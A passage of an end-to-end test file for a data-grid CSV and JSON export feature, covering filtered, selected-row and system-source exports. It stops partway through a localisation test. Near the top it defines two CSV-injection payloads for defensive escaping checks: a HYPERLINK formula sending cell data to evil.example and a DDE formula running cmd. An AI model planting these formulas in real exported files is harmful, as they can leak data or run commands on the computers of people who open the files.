/**
 * Copyright (c) 2025-2026 ESSENTIAL SERVICES
 *
 * This source code is licensed under the Business Source License 1.1
 * found in the LICENSE.md file in the root directory of this source tree.
 */

import { readFile } from 'node:fs/promises'
import { test, expect } from '@/specs/fixtures'
import { waitForIslandReady } from '@/specs/fixtures/island'
import { commitFilterRow, pickFilterField } from '@/specs/helpers/filter-bar-rows'
import type { APIRequestContext, Page } from '@playwright/test'

test.use({ serverMode: 'inprocess' })

/**
 * E2E Tests for Export Workflow (Full Table, Selected Rows, JSON)
 *
 * Source: docs/user-stories/as-end-user/pages/data-components/csv-import-export.md
 * User Story: US-PAGES-DATA-COMPONENTS-CSV-IMPORT-EXPORT-002
 *
 * A grid draws no toolbar. A whole-table export is a button on the
 * page — `{ type: fetch, mode: download, url: /api/tables/<t>/export?format=… }`,
 * the one the library block `block/data-table-toolbar` places — and the export
 * of what a reader picked is the grid's own Export selected, offered on
 * `selection`. An export of the rows a filter leaves is therefore the reader
 * filtering (with a filter bar composed above the grid), ticking what is left
 * and exporting the selection.
 */

/**
 * The admin APP-CSV-EXPORT-SELECTED-004 signs in as. Every `/api/admin/*` read
 * is admin-gated, and that test's grid is fed by one — so an ordinary user would
 * leave it empty and take its controls with it.
 */
const ADMIN_FOR_SYSTEM_SOURCE = {
  email: 'admin@test.example',
  password: 'AdminPass123!',
  name: 'Export Admin',
}

/**
 * The two classic CSV-injection payloads, as a visitor would type them, and the
 * exact cell each must become in an exported CSV: a leading `'` so the
 * spreadsheet reads text, then ordinary RFC 4180 quoting (the HYPERLINK carries
 * commas and quotes, so it is quoted and its quotes doubled; the DDE call needs
 * no quoting).
 */
const FORMULA_HYPERLINK = '=HYPERLINK("https://evil.example/?"&A2,"Open")'
const FORMULA_HYPERLINK_CELL = `"'=HYPERLINK(""https://evil.example/?""&A2,""Open"")"`
const FORMULA_DDE = "=cmd|' /C calc'!A0"
const FORMULA_DDE_CELL = "'=cmd|' /C calc'!A0"

/**
 * Add `<field> <operator> <value>` in the filter bar composed above a grid,
 * which publishes the condition on the channel the grid subscribes to.
 */
const filterInBar = async (
  page: Page,
  field: string,
  operator: string,
  value: string
): Promise<void> => {
  await waitForIslandReady(page, '[data-island="filter-bar"]')
  await pickFilterField(page, field)
  await page.locator('[data-filter-operator-select]').last().selectOption(operator)
  await page.locator('[data-filter-value-input]').last().fill(value)
  await commitFilterRow(page)
}

/**
 * A joinery's quotes, each linked to the suppliers whose timber and hardware
 * it needs (APP-CSV-JSON-EXPORT-003, APP-CSV-EXPORT-006, -007).
 */
const joineryQuotesApp = {
  name: 'joinery-quote-exports',
  auth: { strategies: [{ type: 'emailAndPassword' as const }] },
  tables: [
    {
      id: 2,
      name: 'suppliers',
      fields: [{ id: 1, name: 'name', type: 'single-line-text' as const }],
      permissions: { read: 'authenticated' as const, create: ['admin'], update: ['admin'] },
    },
    {
      id: 1,
      name: 'quotes',
      fields: [
        { id: 1, name: 'reference', type: 'single-line-text' as const },
        { id: 2, name: 'amount', type: 'decimal' as const },
        {
          id: 3,
          name: 'suppliers',
          type: 'relationship' as const,
          relatedTable: 'suppliers',
          relationType: 'many-to-many' as const,
          reciprocalField: 'quotes',
          displayField: 'name',
        },
      ],
      permissions: {
        read: 'authenticated' as const,
        create: ['admin'],
        update: ['admin'],
        delete: ['admin'],
      },
    },
  ],
}

/** Two suppliers and the quote that needs both, created by the signed-in admin. */
const seedQuoteWithSuppliers = async (
  request: APIRequestContext
): Promise<{ readonly supplierIds: readonly (string | number)[] }> => {
  const supplierIds: (string | number)[] = []
  for (const name of ['Scierie du Hainaut', 'Quincaillerie Morel']) {
    const created = await request.post('/api/tables/suppliers/records', {
      data: { fields: { name } },
    })
    expect(created.status(), await created.text()).toBe(201)
    supplierIds.push(((await created.json()) as { readonly id: string | number }).id)
  }
  const quote = await request.post('/api/tables/quotes/records', {
    data: { fields: { reference: 'DV-2026-0142', amount: 1250.5, suppliers: supplierIds } },
  })
  expect(quote.status(), await quote.text()).toBe(201)
  return { supplierIds }
}

/**
 * Site visits — a day, an address, a crew size — of which the built-in
 * defaults let a viewer read no field, in a grid she may tick rows of
 * (APP-CSV-EXPORT-SELECTED-008).
 */
const siteVisitsGridApp = {
  name: 'joinery-site-visits',
  auth: { strategies: [{ type: 'emailAndPassword' as const }] },
  tables: [
    {
      id: 1,
      name: 'site_visits',
      fields: [
        { id: 1, name: 'visit_day', type: 'date' as const },
        { id: 2, name: 'address', type: 'long-text' as const },
        { id: 3, name: 'crew_size', type: 'integer' as const },
      ],
      permissions: { read: 'authenticated' as const },
    },
  ],
  pages: [
    {
      name: 'site-visits',
      path: '/site-visits',
      meta: { lang: 'en-GB', title: 'Site visits', description: 'Visits booked on site' },
      components: [
        {
          type: 'table',
          dataSource: { table: 'site_visits' },
          selection: { mode: 'multiple' },
        },
      ],
    },
  ],
} as const

test.describe('US-PAGES-DATA-COMPONENTS-CSV-IMPORT-EXPORT-002: Export Workflow', () => {
  // ============================================================================
  // Sub-feature: Export Table to CSV (APP-CSV-EXPORT-001..005)
  // ============================================================================

  test(
    'APP-CSV-EXPORT-001: should download CSV file with all visible rows when user clicks Export',
    { tag: ['@spec', '@domain:pages'] },
    async ({ page, startServerWithSchema, createAuthenticatedUser, executeQuery }) => {
      // GIVEN: A table with records
      await startServerWithSchema({
        name: 'test-app',
        auth: { strategies: [{ type: 'emailAndPassword' }] },
        tables: [
          {
            name: 'contacts',
            fields: [
              { name: 'name', type: 'single-line-text' },
              { name: 'email', type: 'single-line-text' },
              { name: 'company', type: 'single-line-text' },
            ],
          },
        ],
        pages: [
          {
            name: 'contacts-list',
            path: '/contacts',
            meta: { lang: 'en-US', title: 'Contacts', description: 'Contacts list' },
            components: [
              {
                type: 'button',
                content: 'Export CSV',
                action: {
                  type: 'fetch',
                  mode: 'download',
                  url: '/api/tables/contacts/export?format=csv',
                  filename: 'contacts.csv',
                },
              },
              {
                type: 'table',
                props: { id: 'contacts-table' },
                dataSource: { table: 'contacts', mode: 'list' },
              },
            ],
          },
        ],
      })

      await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })

      await executeQuery([
        "INSERT INTO contacts (name, email, company) VALUES ('Alice Martin', 'alice@acme.example', 'Acme Corp')",
        "INSERT INTO contacts (name, email, company) VALUES ('Bob Wilson', 'bob@globex.example', 'Globex Inc')",
        "INSERT INTO contacts (name, email, company) VALUES ('Clara Lee', 'clara@initech.example', 'Initech')",
      ])

      // WHEN: The user clicks the Export CSV button composed above the grid
      await page.goto('/contacts')
      const [download] = await Promise.all([
        page.waitForEvent('download'),
        page.getByRole('button', { name: 'Export CSV' }).click(),
      ])

      // THEN: A CSV file downloads containing all visible rows
      expect(download.suggestedFilename()).toMatch(/contacts.*\.csv$/i)

      const content = await download.path().then((p) => readFile(p!, 'utf-8'))
      expect(content).toContain('Alice Martin')
      expect(content).toContain('Bob Wilson')
      expect(content).toContain('Clara Lee')
      expect(content).toContain('alice@acme.example')
    }
  )

  test(
    'APP-CSV-EXPORT-002: should export only filtered records when filters are active',
    { tag: ['@spec', '@domain:pages'] },
    async ({ page, startServerWithSchema, createAuthenticatedUser, executeQuery }) => {
      // GIVEN: A multi-select grid with a filter bar composed above it
      await startServerWithSchema({
        name: 'test-app',
        auth: { strategies: [{ type: 'emailAndPassword' }] },
        tables: [
          {
            name: 'tasks',
            fields: [
              { name: 'title', type: 'single-line-text' },
              { name: 'status', type: 'single-line-text' },
              { name: 'priority', type: 'single-line-text' },
            ],
          },
        ],
        pages: [
          {
            name: 'tasks-list',
            path: '/tasks',
            meta: { lang: 'en-US', title: 'Tasks', description: 'Tasks list' },
            components: [
              {
                type: 'filter-bar',
                publishes: { bindTo: 'tasks' },
                fieldsFrom: { table: 'tasks' },
              },
              {
                type: 'table',
                props: { id: 'tasks-table' },
                dataSource: { table: 'tasks', mode: 'list', bindTo: 'tasks', sharedFilter: {} },
                selection: { mode: 'multiple', showCheckboxes: true },
              },
            ],
          },
        ],
      })

      await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })

      await executeQuery([
        "INSERT INTO tasks (title, status, priority) VALUES ('Fix login bug', 'done', 'high')",
        "INSERT INTO tasks (title, status, priority) VALUES ('Design dashboard', 'in-progress', 'medium')",
        "INSERT INTO tasks (title, status, priority) VALUES ('Write docs', 'done', 'low')",
        "INSERT INTO tasks (title, status, priority) VALUES ('Setup CI', 'in-progress', 'high')",
      ])

      // WHEN: The user filters to "done" tasks in the filter bar, ticks the
      // rows the filter leaves and exports the selection
      await page.goto('/tasks')
      await filterInBar(page, 'status', 'eq', 'done')
      await expect(page.getByRole('row', { name: /Design dashboard/i })).toHaveCount(0)
      for (const title of [/Fix login bug/i, /Write docs/i]) {
        await page.getByRole('row', { name: title }).getByRole('checkbox').check()
      }
      const [download] = await Promise.all([
        page.waitForEvent('download'),
        page.getByRole('button', { name: 'Export selected', exact: true }).click(),
      ])

      // THEN: Only filtered records are included in the CSV
      const content = await download.path().then((p) => readFile(p!, 'utf-8'))
      expect(content).toContain('Fix login bug')
      expect(content).toContain('Write docs')
      expect(content).not.toContain('Design dashboard')
      expect(content).not.toContain('Setup CI')
    }
  )

  test(
    'APP-CSV-EXPORT-003: should export only the columns the grid declares',
    { tag: ['@spec', '@domain:pages'] },
    async ({ page, startServerWithSchema, createAuthenticatedUser, executeQuery }) => {
      // GIVEN: an employee grid whose author lists three columns and leaves the
      // salary out. Which fields a grid shows is configuration — its `columns`,
      // or the fields of the view it binds — never a reader's toggle.
      await startServerWithSchema({
        name: 'test-app',
        auth: { strategies: [{ type: 'emailAndPassword' }] },
        tables: [
          {
            name: 'employees',
            fields: [
              { name: 'name', type: 'single-line-text' },
              { name: 'email', type: 'single-line-text' },
              { name: 'department', type: 'single-line-text' },
              { name: 'salary', type: 'number' },
            ],
          },
        ],
        pages: [
          {
            name: 'employees-list',
            path: '/employees',
            meta: { lang: 'en-US', title: 'Employees', description: 'Employee list' },
            components: [
              {
                type: 'table',
                props: { id: 'employees-table' },
                dataSource: { table: 'employees', mode: 'list' },
                selection: { mode: 'multiple', showCheckboxes: true },
                columns: [{ field: 'name' }, { field: 'email' }, { field: 'department' }],
              },
            ],
          },
        ],
      })

      await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })

      await executeQuery([
        "INSERT INTO employees (name, email, department, salary) VALUES ('Alice Martin', 'alice@acme.example', 'Engineering', 95000)",
      ])

      // WHEN: the reader ticks the row and exports the selection as CSV
      await page.goto('/employees')
      await waitForIslandReady(page, '[data-island="table"]')
      await expect(page.locator('#employees-table')).toContainText('Alice Martin')
      // No column panel is offered: the visible fields are not hers to change
      await expect(page.getByRole('button', { name: /^columns$/i })).toHaveCount(0)
      await page
        .getByRole('row', { name: /Alice Martin/i })
        .getByRole('checkbox')
        .check()
      const [download] = await Promise.all([
        page.waitForEvent('download'),
        page.getByRole('button', { name: 'Export selected', exact: true }).click(),
      ])

      // THEN: the file carries the declared columns and nothing else
      const content = await download.path().then((p) => readFile(p!, 'utf-8'))
      expect(content).toContain('name')
      expect(content).toContain('email')
      expect(content).toContain('department')
      expect(content).not.toContain('salary')
      expect(content).not.toContain('95000')
    }
  )

  test(
    'APP-CSV-EXPORT-004: should format values as displayed (not raw database values) in exported CSV',
    { tag: ['@spec', '@domain:pages'] },
    async ({ page, startServerWithSchema, createAuthenticatedUser, executeQuery }) => {
      // GIVEN: A table with formatted values (currency, dates)
      await startServerWithSchema({
        name: 'test-app',
        auth: { strategies: [{ type: 'emailAndPassword' }] },
        tables: [
          {
            name: 'invoices',
            fields: [
              { name: 'client', type: 'single-line-text' },
              { name: 'amount', type: 'number' },
              { name: 'due_date', type: 'single-line-text' },
              { name: 'status', type: 'single-line-text' },
            ],
          },
        ],
        pages: [
          {
            name: 'invoices-list',
            path: '/invoices',
            meta: { lang: 'en-US', title: 'Invoices', description: 'Invoices list' },
            components: [
              {
                type: 'button',
                content: 'Export CSV',
                action: {
                  type: 'fetch',
                  mode: 'download',
                  url: '/api/tables/invoices/export?format=csv',
                  filename: 'invoices.csv',
                },
              },
              {
                type: 'table',
                props: { id: 'invoices-table' },
                dataSource: { table: 'invoices', mode: 'list' },
              },
            ],
          },
        ],
      })

      await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })

      await executeQuery([
        "INSERT INTO invoices (client, amount, due_date, status) VALUES ('Acme Corp', 1500, '2026-03-15', 'paid')",
        "INSERT INTO invoices (client, amount, due_date, status) VALUES ('Globex Inc', 2750, '2026-04-01', 'pending')",
      ])

      // WHEN: The user exports the table with the Export CSV button
      await page.goto('/invoices')
      const [download] = await Promise.all([
        page.waitForEvent('download'),
        page.getByRole('button', { name: 'Export CSV' }).click(),
      ])

      // THEN: Values are formatted as displayed (not raw database values)
      const content = await download.path().then((p) => readFile(p!, 'utf-8'))
      expect(content).toContain('Acme Corp')
      expect(content).toContain('1500')
      expect(content).toContain('2026-03-15')
    }
  )

  test(
    'APP-CSV-EXPORT-005: should stream large exports via the API endpoint',
    { tag: ['@spec', '@domain:pages'] },
    async ({ request, startServerWithSchema, createAuthenticatedUser, executeQuery }) => {
      // GIVEN: A large table (100+ records for test purposes)
      await startServerWithSchema({
        name: 'test-app',
        auth: { strategies: [{ type: 'emailAndPassword' }] },
        tables: [
          {
            name: 'products',
            fields: [
              { name: 'name', type: 'single-line-text' },
              { name: 'sku', type: 'single-line-text' },
              { name: 'price', type: 'number' },
            ],
          },
        ],
      })

      await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })

      const inserts = Array.from(
        { length: 100 },
        (_, i) =>
          `INSERT INTO products (name, sku, price) VALUES ('Product ${i + 1}', 'SKU-${String(i + 1).padStart(4, '0')}', ${(i + 1) * 10})`
      )
      await executeQuery(inserts)

      // WHEN: The export API is called directly
      const response = await request.get('/api/tables/products/export?format=csv')

      // THEN: The response streams a valid CSV with all records
      expect(response.status()).toBe(200)
      expect(response.headers()['content-type']).toContain('text/csv')
      expect(response.headers()['content-disposition']).toContain('attachment')

      const body = await response.text()
      const lines = body.trim().split('\n')
      // Header row + 100 data rows
      expect(lines).toHaveLength(101)
      expect(body).toContain('SKU-0001')
      expect(body).toContain('SKU-0100')
    }
  )

  // ============================================================================
  // Sub-feature: Export Selected Rows (APP-CSV-EXPORT-SELECTED-001..006)
  // ============================================================================

  test(
    'APP-CSV-EXPORT-SELECTED-001: should export only selected rows to CSV',
    { tag: ['@spec', '@domain:pages'] },
    async ({ page, startServerWithSchema, createAuthenticatedUser, executeQuery }) => {
      // GIVEN: Selected rows in a table
      await startServerWithSchema({
        name: 'test-app',
        auth: { strategies: [{ type: 'emailAndPassword' }] },
        tables: [
          {
            name: 'projects',
            fields: [
              { name: 'name', type: 'single-line-text' },
              { name: 'client', type: 'single-line-text' },
              { name: 'budget', type: 'number' },
            ],
          },
        ],
        pages: [
          {
            name: 'projects-list',
            path: '/projects',
            meta: { lang: 'en-US', title: 'Projects', description: 'Projects list' },
            components: [
              {
                type: 'table',
                props: { id: 'projects-table' },
                dataSource: { table: 'projects', mode: 'list' },
                selection: { mode: 'multiple', showCheckboxes: true },
              },
            ],
          },
        ],
      })

      await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })

      await executeQuery([
        "INSERT INTO projects (name, client, budget) VALUES ('Website Redesign', 'Acme Corp', 25000)",
        "INSERT INTO projects (name, client, budget) VALUES ('Mobile App', 'Globex Inc', 50000)",
        "INSERT INTO projects (name, client, budget) VALUES ('API Integration', 'Initech', 15000)",
        "INSERT INTO projects (name, client, budget) VALUES ('Data Migration', 'Umbrella Co', 35000)",
      ])

      // WHEN: The user selects two rows and clicks "Export selected"
      await page.goto('/projects')
      // Wait for the table island to hydrate before interacting with rows.
      // Without this the SSR skeleton (which has no rows or checkboxes) wins
      // a race against any auto-waiting locator and causes per-test timeouts
      // that look like a hang on CI.
      await waitForIslandReady(page, '[data-island="table"]')
      await expect(page.getByRole('row', { name: /Website Redesign/i })).toBeVisible()
      await page
        .getByRole('row', { name: /Website Redesign/i })
        .getByRole('checkbox')
        .check()
      await page
        .getByRole('row', { name: /API Integration/i })
        .getByRole('checkbox')
        .check()

      // Register the download listener BEFORE the click so we never miss the
      // "download" event (the click navigates via window.location.href, which
      // the browser turns into a download because the response carries
      // Content-Disposition: attachment).
      const [download] = await Promise.all([
        page.waitForEvent('download'),
        page.getByRole('button', { name: 'Export selected', exact: true }).click(),
      ])

      // THEN: Only the selected rows are exported to CSV
      const content = await download.path().then((p) => readFile(p!, 'utf-8'))
      expect(content).toContain('Website Redesign')
      expect(content).toContain('API Integration')
      expect(content).not.toContain('Mobile App')
      expect(content).not.toContain('Data Migration')
    }
  )

  test(
    'APP-CSV-EXPORT-SELECTED-002: should draw no Export selected while no row is selected, and offer it once one is',
    { tag: ['@spec', '@domain:pages'] },
    async ({ page, startServerWithSchema, createAuthenticatedUser, executeQuery }) => {
      // GIVEN: A multi-select table with no rows selected
      await startServerWithSchema({
        name: 'test-app',
        auth: { strategies: [{ type: 'emailAndPassword' }] },
        tables: [
          {
            name: 'projects',
            fields: [
              { name: 'name', type: 'single-line-text' },
              { name: 'client', type: 'single-line-text' },
            ],
          },
        ],
        pages: [
          {
            name: 'projects-list',
            path: '/projects',
            meta: { lang: 'en-US', title: 'Projects', description: 'Projects list' },
            components: [
              {
                type: 'table',
                props: { id: 'projects-table' },
                dataSource: { table: 'projects', mode: 'list' },
                selection: { mode: 'multiple', showCheckboxes: true },
              },
            ],
          },
        ],
      })

      await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })

      await executeQuery([
        "INSERT INTO projects (name, client) VALUES ('Website Redesign', 'Acme Corp')",
      ])

      // WHEN: The page renders with no rows selected
      await page.goto('/projects')
      await waitForIslandReady(page, '[data-island="table"]')

      // THEN: no "Export selected" is drawn: the selection bar, which holds it,
      // appears only once a row is checked
      const exportSelectedButton = page.getByRole('button', {
        name: 'Export selected',
        exact: true,
      })
      await expect(page.getByRole('row', { name: /Website Redesign/i })).toBeVisible()
      await expect(exportSelectedButton).toHaveCount(0)

      // WHEN: the user checks the row
      await page
        .getByRole('row', { name: /Website Redesign/i })
        .getByRole('checkbox')
        .check()

      // THEN: the export is offered, ready to use
      await expect(exportSelectedButton).toBeVisible()
      await expect(exportSelectedButton).toBeEnabled()
    }
  )

  test(
    'APP-CSV-EXPORT-SELECTED-003: should export large selection via API with record IDs',
    { tag: ['@spec', '@domain:pages'] },
    async ({ request, startServerWithSchema, createAuthenticatedUser, executeQuery }) => {
      // GIVEN: 50 records to select and export
      await startServerWithSchema({
        name: 'test-app',
        auth: { strategies: [{ type: 'emailAndPassword' }] },
        tables: [
          {
            name: 'orders',
            fields: [
              { name: 'order_number', type: 'single-line-text' },
              { name: 'customer', type: 'single-line-text' },
              { name: 'total', type: 'number' },
            ],
          },
        ],
      })

      await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })

      const inserts = Array.from(
        { length: 50 },
        (_, i) =>
          `INSERT INTO orders (order_number, customer, total) VALUES ('ORD-${String(i + 1).padStart(4, '0')}', 'Customer ${i + 1}', ${(i + 1) * 100})`
      )
      await executeQuery(inserts)

      // WHEN: The export endpoint is called with a recordIds filter (this is
      // the same wire shape the table island uses for "Export selected":
      // GET /api/tables/{table}/export?format=csv&recordIds=1,2,3,...)
      const recordIds = Array.from({ length: 50 }, (_, i) => i + 1).join(',')
      const fields = ['order_number', 'customer', 'total'].join(',')
      const response = await request.get(
        `/api/tables/orders/export?format=csv&recordIds=${recordIds}&fields=${fields}`
      )

      // THEN: The export completes with all selected records
      expect(response.status()).toBe(200)
      expect(response.headers()['content-type']).toContain('text/csv')

      const body = await response.text()
      expect(body).toContain('ORD-0001')
      expect(body).toContain('ORD-0050')
      const lines = body.trim().split('\n')
      expect(lines).toHaveLength(51) // header + 50 rows
    }
  )

  test(
    'APP-CSV-EXPORT-SELECTED-004: a selection export on a system-source grid downloads the ticked rows without reaching an endpoint',
    { tag: ['@spec', '@domain:pages'] },
    async ({ page, startServerWithSchema, signIn }) => {
      // GIVEN: a grid fed by a system read endpoint rather than a DB table, and
      // offering multi-row selection. `/api/admin/automations` is the catalogue
      // of automations DECLARED in config, so the two below are its two rows and
      // the grid is populated without seeding anything. Each catalogue item
      // carries `{ name, trigger, state }`, so the two declared columns below
      // resolve to `nightly-digest,cron` and `weekly-digest,cron`.
      //
      // The page composes no whole-feed export button. The selection export is the grid's own
      // control, offered on `selection` alone, and it works over a read endpoint as it does over a
      // table.
      await startServerWithSchema(
        {
          name: 'test-app',
          auth: { strategies: [{ type: 'emailAndPassword' }] },
          tables: [{ name: 'articles', fields: [{ name: 'views', type: 'number' }] }],
          automations: [
            {
              name: 'nightly-digest',
              trigger: { type: 'cron', expression: '0 3 * * *', timezone: 'UTC' },
              actions: [
                {
                  name: 'bumpViews',
                  type: 'record',
                  operator: 'update',
                  props: {
                    table: 'articles',
                    data: { views: 1 },
                    filter: {
                      conditions: [{ field: 'views', operator: 'greaterThanOrEqual', value: 0 }],
                    },
                  },
                },
              ],
            },
            {
              name: 'weekly-digest',
              trigger: { type: 'cron', expression: '0 4 * * 1', timezone: 'UTC' },
              actions: [
                {
                  name: 'bumpViewsWeekly',
                  type: 'record',
                  operator: 'update',
                  props: {
                    table: 'articles',
                    data: { views: 2 },
                    filter: {
                      conditions: [{ field: 'views', operator: 'greaterThanOrEqual', value: 0 }],
                    },
                  },
                },
              ],
            },
          ],
          pages: [
            {
              id: 'automations',
              name: 'automations-list',
              path: '/automations',
              meta: { lang: 'en-US', title: 'Automations', description: 'Declared automations' },
              components: [
                {
                  type: 'table',
                  props: { id: 'automations-table' },
                  dataSource: {
                    system: {
                      endpoint: '/api/admin/automations',
                      rowsKey: 'items',
                      idKey: 'name',
                    },
                  },
                  columns: [
                    { field: 'name', label: 'Name' },
                    { field: 'trigger', label: 'Trigger' },
                  ],
                  selection: { mode: 'multiple', showCheckboxes: true },
                  emptyMessage: 'No automations',
                },
              ],
            },
          ],
        },
        { adminBootstrap: ADMIN_FOR_SYSTEM_SOURCE }
      )
      await signIn({
        email: ADMIN_FOR_SYSTEM_SOURCE.email,
        password: ADMIN_FOR_SYSTEM_SOURCE.password,
      })

      // Every request the page makes, watched for the malformed shape. Collected from before the
      // first navigation, so that the document request a `window.location.href` assignment fires is
      // caught too: it leaves no other trace.
      const malformed: string[] = []
      page.on('request', (r) => {
        if (r.url().includes('/api/tables//')) malformed.push(r.url())
      })

      await page.goto('/automations')
      await waitForIslandReady(page, '[data-island="table"]')

      // CONTROL 1: the grid is real and populated. Without this, a later
      // "nothing malformed was requested" would also pass on a page that
      // rendered no grid at all.
      await expect(page.getByRole('cell', { name: 'nightly-digest' })).toBeVisible()

      // CONTROL 2: the selection actually arms. Without this, a later "the right
      // row was exported" could not distinguish a working export from a grid
      // whose checkboxes do nothing.
      const rowCheckbox = page.getByRole('checkbox', { name: 'Select row 1', exact: true })
      await rowCheckbox.click()
      await expect(rowCheckbox).toBeChecked()

      // WHEN: the selection export is activated. The control is present and armed — asserted rather
      // than probed, because a system-source grid HAS this button.
      const exportSelected = page.getByRole('button', {
        name: 'Export selected',
        exact: true,
      })
      await expect(exportSelected).toBeEnabled()
      const [download] = await Promise.all([page.waitForEvent('download'), exportSelected.click()])

      // THEN: a CSV arrives, named after the read endpoint's last segment —
      // `/api/admin/automations` → `automations-<YYYY-MM-DD>.csv`, the same
      // `<subject>-<date>.csv` shape every server-side CSV download already
      // uses. A generic `export.csv` fails here on purpose: an operator who
      // exported three grids has to be able to tell the three files apart.
      expect(download.suggestedFilename()).toMatch(/^automations-\d{4}-\d{2}-\d{2}\.csv$/)

      // AND: it holds exactly the ticked row, over exactly the declared columns.
      // The header names the column IDS rather than the labels, matching what
      // the DB-table export sends as `fields=` and what APP-CSV-JSON-EXPORT-002
      // requires of the JSON export.
      const content = await download.path().then((p) => readFile(p!, 'utf-8'))
      const lines = content.trim().split(/\r?\n/)
      expect(lines[0]).toBe('name,trigger')
      expect(lines).toHaveLength(2)
      expect(lines[1]).toBe('nightly-digest,cron')
      // The row NOT ticked is absent — without this the assertions above would
      // pass on an export that ignored the selection and happened to order
      // `nightly-digest` first.
      expect(content).not.toContain('weekly-digest')

      // AND: no request reaches for a table's export route. A system source has no DB table, so its
      // name is the empty string and `/api/tables/${name}/export` collapses to
      // `/api/tables//export` — which routes nowhere and answers 404.
      expect(malformed).toEqual([])
    }
  )

  test(
    'APP-CSV-EXPORT-SELECTED-005: a table-bound selection export still goes through the records export route',
    { tag: ['@spec', '@domain:pages'] },
    async ({ page, startServerWithSchema, createAuthenticatedUser, executeQuery }) => {
      // GIVEN: the DB-table twin of the grid above — same control, same tick,
      // different source.
      //
      // This is the control for APP-CSV-EXPORT-SELECTED-004: serialising the held rows on EVERY
      // grid would satisfy -004 and break APP-CSV-EXPORT-SELECTED-003, whose 50-row selection is
      // served by the endpoint precisely because it can reach rows the client is not holding. A DB
      // table has a server that can re-read a selection; a read endpoint does not, and that
      // asymmetry is the contract.
      await startServerWithSchema({
        name: 'test-app',
        auth: { strategies: [{ type: 'emailAndPassword' }] },
        tables: [
          {
            name: 'invoices',
            fields: [
              { name: 'reference', type: 'single-line-text' },
              { name: 'client', type: 'single-line-text' },
            ],
          },
        ],
        pages: [
          {
            name: 'invoices-list',
            path: '/invoices',
            meta: { lang: 'en-US', title: 'Invoices', description: 'Invoices list' },
            components: [
              {
                type: 'table',
                props: { id: 'invoices-table' },
                dataSource: { table: 'invoices', mode: 'list' },
                selection: { mode: 'multiple', showCheckboxes: true },
              },
            ],
          },
        ],
      })

      await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })

      await executeQuery([
        "INSERT INTO invoices (reference, client) VALUES ('INV-001', 'Acme Corp')",
        "INSERT INTO invoices (reference, client) VALUES ('INV-002', 'Globex Inc')",
      ])

      // Watch every request from before the navigation, so the document request
      // a `window.location.href` assignment fires is caught — that assignment is
      // the whole observable behaviour of this path.
      const exportRequests: string[] = []
      page.on('request', (r) => {
        if (r.url().includes('/export')) exportRequests.push(r.url())
      })

      await page.goto('/invoices')
      await waitForIslandReady(page, '[data-island="table"]')

      // CONTROL: the grid is populated, so a later empty request list would mean
      // "the export did not fire" rather than "the page never rendered".
      await expect(page.getByRole('cell', { name: 'INV-001' })).toBeVisible()

      // WHEN: the operator ticks one row and exports the selection
      const rowCheckbox = page.getByRole('checkbox', { name: 'Select row 1', exact: true })
      await rowCheckbox.click()
      await expect(rowCheckbox).toBeChecked()

      const [download] = await Promise.all([
        page.waitForEvent('download'),
        page.getByRole('button', { name: 'Export selected', exact: true }).click(),
      ])

      // THEN: the records export route was consulted, carrying the selection as
      // `recordIds` — the wire shape APP-CSV-EXPORT-SELECTED-003 exercises
      // directly.
      const exportUrl = exportRequests.find((u) => u.includes('/api/tables/invoices/export'))
      expect(exportUrl).toBeDefined()
      expect(exportUrl).toContain('format=csv')
      expect(exportUrl).toContain('recordIds=')

      // AND: the server answered with the ticked row alone. Without this the
      // URL assertion above would pass on a request that 404ed.
      const content = await download.path().then((p) => readFile(p!, 'utf-8'))
      expect(content).toContain('INV-001')
      expect(content).not.toContain('INV-002')
    }
  )

  /**
   * The grid's selection-export label is an interpreter string, `datatable.exportSelected`,
   * resolved on the server in the page language (the island holds no catalog of
   * its own) — so a French app reads it in French in both the visible text and
   * the accessible name. An app catalog entry under that same key overrides the
   * engine's wording; this fixture declares none, so the French it expects is the
   * engine's own.
   *
   * SCOPE: this covers `Export selected` alone; the rest of the grid's chrome
   * is outside this criterion.
   */
  test(
    'APP-CSV-EXPORT-SELECTED-006: the Export selected label is read in the page language, in its text and its accessible name',
    { tag: ['@spec', '@domain:pages'] },
    async ({ page, startServerWithSchema, createAuthenticatedUser, executeQuery }) => {
      // GIVEN: an app whose operators work in French — a default language, a
      // catalog, and a grid they can tick rows in.
      await startServerWithSchema({
        name: 'test-app',
        auth: { strategies: [{ type: 'emailAndPassword' }] },
        languages: {
          default: 'fr',
          fallback: 'en',
          supported: [
            { code: 'fr', locale: 'fr-FR', label: 'Français', direction: 'ltr' },
            { code: 'en', locale: 'en-US', label: 'English', direction: 'ltr' },
          ],
          // Only the CONTROL's key. The selection-export label is the engine's own
          // `datatable.exportSelected` string, translated without any app
          // catalog entry — so the app supplies none for it.
          translations: {
            en: { 'common.save': 'Save' },
            fr: { 'common.save': 'Enregistrer' },
          },
        },
        tables: [
          {
            name: 'contrats',
            fields: [
              { name: 'reference', type: 'single-line-text' },
              { name: 'client', type: 'single-line-text' },
            ],
          },
        ],
        pages: [
          {
            name: 'contrats-list',
            path: '/contrats',
            meta: { lang: 'fr-FR', title: 'Contrats', description: 'Liste des contrats' },
            components: [
              // The CONTROL, and it is why this spec can tell a missing
              // translation from a missing catalog. A plain `$t:` on an ordinary
              // component exercises the same server-side substitution the grid
              // chrome needs; if this renders English, the finding below is about
              // the fixture rather than about the grid.
              { type: 'button', children: ['$t:common.save'] },
              {
                type: 'table',
                props: { id: 'contrats-table' },
                dataSource: { table: 'contrats', mode: 'list' },
                selection: { mode: 'multiple', showCheckboxes: true },
              },
            ],
          },
        ],
      })

      await createAuthenticatedUser({ email: 'user@test.example', password: 'Pass1234!' })
      await executeQuery([
        "INSERT INTO contrats (reference, client) VALUES ('CT-001', 'Mairie de Valbrume')",
        "INSERT INTO contrats (reference, client) VALUES ('CT-002', 'CCI Loire')",
      ])

      // WHEN: an operator opens the grid
      await page.goto('/contrats')
      await waitForIslandReady(page, '[data-island="table"]')

      // CONTROL FIRST: the catalog reached this page. Everything below is a
      // claim that ONE string failed to be translated, which is worth nothing
      // if none of them were.
      await expect(
